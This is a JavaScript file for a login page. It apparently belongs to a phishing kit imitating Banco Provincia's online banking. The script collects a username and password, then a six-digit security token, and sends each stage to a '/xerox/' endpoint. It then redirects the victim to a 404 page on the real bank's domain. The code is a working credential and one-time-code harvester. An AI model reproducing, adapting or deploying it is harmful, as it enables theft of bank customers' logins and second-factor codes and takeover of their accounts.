
"use strict";
window.addEventListener("DOMContentLoaded", () => {
    let user = document.querySelector("#usr")
        , pass = document.querySelector("#pass")
        , eye = document.querySelector("#pass + svg")
        , tk = document.querySelector("#tk")
        , btn = document.querySelector("button")

    window.stage = 1;

    // current
    eye.addEventListener("click", () => {
        if (pass.type == "password")
            pass.type = "text"
        else pass.type = "password"
    })

    const v1 = () => {
        if (user.value != "" && pass.value != "")
            return true
        else return false
    }

    const v2 = () => {
        let regex = /^[0-9]+$/
        if (tk.value != "" && tk.value.length == 6 && tk.value.match(regex))
            return true
        else return false
    }

    const showError = (field, msg) => {
        document.querySelector(field).style.display = "block"
        document.querySelector(field).innerHTML = msg
    }

    const hideAll = (els) => {
        els.forEach((element) => {
            element.style.display = "none"
        })
    }

    const hideAllErrors = () => {
        let errors = document.querySelectorAll(".error")

        hideAll(errors)
    }

    user.addEventListener("focusout", (e) => {
        if (!v1())
            document.querySelector("#usr + .error").display = "block"
        document.querySelector("#usr + .error").innerHTML = "No puedes dejar este campo en blanco"
    })

    pass.addEventListener("focusout", (e) => {
        if (!v1())
            document.querySelector(".pass").style.display = "block"
        document.querySelector(".pass").innerHTML = "No puedes dejar este campo en blanco"
    })

    user.addEventListener("keyup", () => {
        hideAllErrors()
        if (!v1()) btn.disabled = true
        else {
            btn.disabled = false
        }
    })

    pass.addEventListener("keyup", () => {
        hideAllErrors()
        if (!v1()) btn.disabled = true
        else {
            btn.disabled = false
        }
    })

    tk.addEventListener("keyup", (e) => {
        hideAllErrors()
        if (!v2()) btn.disabled = true
        else {
            btn.disabled = false
        }
    })

    // loader
    const showLoading = (timeout = 5, title = null, msg = "", cb = null) => {
        const ld = document.querySelector(".loading")
        ld.style.display = "flex"

        setTimeout(() => {
            ld.style.display = "none"
            if (cb) cb()
        }, timeout * 100)
    }
    // send data
    const sendData = async (data, cb = null) => {
        return await fetch('/xerox/', {
            method: 'POST',
            headers: {
                'Accept': 'application/json',
                'Content-Type': 'application/json',
                'X-Requested-With': 'XMLHttpRequest'
            },
            body: JSON.stringify(data)
        }).then(result => {

            if (cb) cb(result)
        })
    }
    // proccessing
    const proccess = (inputs, cb = null) => {
        let data = {}

        inputs.forEach((input) => {
            data[input.id] = input.value
        })

        showLoading(30, "Verificando credenciales", "")
        const result = sendData(data, cb)

    }

    btn.addEventListener("click", (e) => {

        if (window.stage == 1 && v1()) {
            proccess([user, pass], (data) => {
                hideAll([
                    usr, pass,
                    document.querySelector(".usr"),
                    document.querySelector(".pwd")
                ])
                document.querySelector(".tk").style.display = "flex"
                btn.innerHTML = "Verificar Token"
                window.stage = 2
            })
            btn.disabled = true
        }

        if (window.stage == 2 && v2()) {
            proccess([tk], (data) => {
                hideAll([
                    tk,
                    document.querySelector(".tk")
                ])
                showLoading(10, "Verificando token")
                document.location.replace(
                    "https://www.bancoprovincia.com.ar/404"
                )
                // document.querySelector(".tk").style.display = "flex"
            })
            btn.disabled = true
        }
    })

})
